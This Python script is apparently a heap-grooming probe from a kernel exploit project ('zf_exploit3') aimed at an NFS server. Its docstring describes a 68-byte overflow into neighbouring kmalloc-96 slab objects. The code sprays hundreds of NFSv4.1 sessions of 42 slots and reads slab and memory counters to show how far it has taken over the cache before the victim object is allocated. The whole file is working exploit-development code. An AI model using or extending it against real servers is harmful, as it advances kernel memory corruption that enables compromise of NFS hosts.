#!/usr/bin/env python3
"""probe_fill.py -- can one NFS client create F filler sessions of 42 slots,
what does it cost, and where does the kmalloc-96 cache stand afterwards?

The non-destructive discovery of zf_exploit3 has to mark every candidate
writer, and a mark writes 68 B starting at slot+0x47, i.e. 47 B into the
kmalloc-96 object at slot+0x60.  That is harmless when the successor is one
of our slots (we repair it) or a free kmalloc-96 chunk (the write stops at
Succ+0x2a, before the freepointer at +0x30), and fatal when it is a live
kernel object that happens to share the slab page.  The fix is to make the
kmalloc-96 cache ours *before* the victim exists: this probe measures the
filler sessions and the cache counters, nothing else.

usage: python3 probe_fill.py [host] [port] [fillers] [prime]
"""
import os
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.dirname(HERE))
sys.path.insert(0, HERE)

import fin_quill as FQ                                          # noqa: E402
import zf_exploit3 as Z                                         # noqa: E402

FQ.xdr_shim(Z)       # big-endian XDR readers, exactly as the real driver

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
FILL = int(sys.argv[3]) if len(sys.argv) > 3 else 512
PRIME = int(sys.argv[4]) if len(sys.argv) > 4 else 0


def slab(name, field):
    try:
        with open("/sys/kernel/slab/%s/%s" % (name, field)) as fh:
            return int(fh.read().split()[0])
    except OSError:
        return -1


def memfree():
    try:
        for line in open("/proc/meminfo"):
            if line.startswith("MemFree:"):
                return int(line.split()[1])
    except OSError:
        pass
    return -1


def log(msg):
    print(msg, flush=True)


def main():
    log("[*] probe_fill host=%s:%d fillers=%d prime=%d slabs96=%d objects96=%d "
        "MemFree=%d" % (HOST, PORT, FILL, PRIME, slab("kmalloc-96", "slabs"),
                        slab("kmalloc-96", "objects"), memfree()))
    stats = {}
    cn = Z.Client(HOST, PORT, stats, "fill")
    clid = cn.exchange_id()
    carrier, cached, reqs = cn.create_session(100, 4)
    log("[*] clientid=%016x carrier=%s cached=%d reqs=%d"
        % (clid, carrier.hex(), cached, reqs))
    t0 = time.time()
    sids = []
    err = None
    for i in range(FILL):
        try:
            sid, c, r = cn.create_session(100, 42, "fill")
        except Exception as exc:                               # noqa: BLE001
            err = repr(exc)
            log("[!] CREATE_SESSION %d failed: %s" % (i, err))
            break
        sids.append(sid)
        if PRIME and i < PRIME:
            ok = 0
            for k in range(42):
                if cn.sequence(sid, 1, 0, k, label="prime")[0] == Z.E_OK:
                    ok += 1
            if ok != 42:
                log("[!] filler %d: primed %d/42" % (i, ok))
        if (i + 1) % 128 == 0:
            log("[*] %d/%d sessions %.2fs slabs96=%d objects96=%d MemFree=%d"
                % (i + 1, FILL, time.time() - t0, slab("kmalloc-96", "slabs"),
                   slab("kmalloc-96", "objects"), memfree()))
    log("[=] created=%d/%d err=%s %.2fs slabs96=%d objects96=%d objs_per_slab=%d "
        "MemFree=%d rpc=%s"
        % (len(sids), FILL, err, time.time() - t0, slab("kmalloc-96", "slabs"),
           slab("kmalloc-96", "objects"), slab("kmalloc-96", "objs_per_slab"),
           memfree(), stats))
    return 0 if len(sids) == FILL else 5


if __name__ == "__main__":
    sys.exit(main())
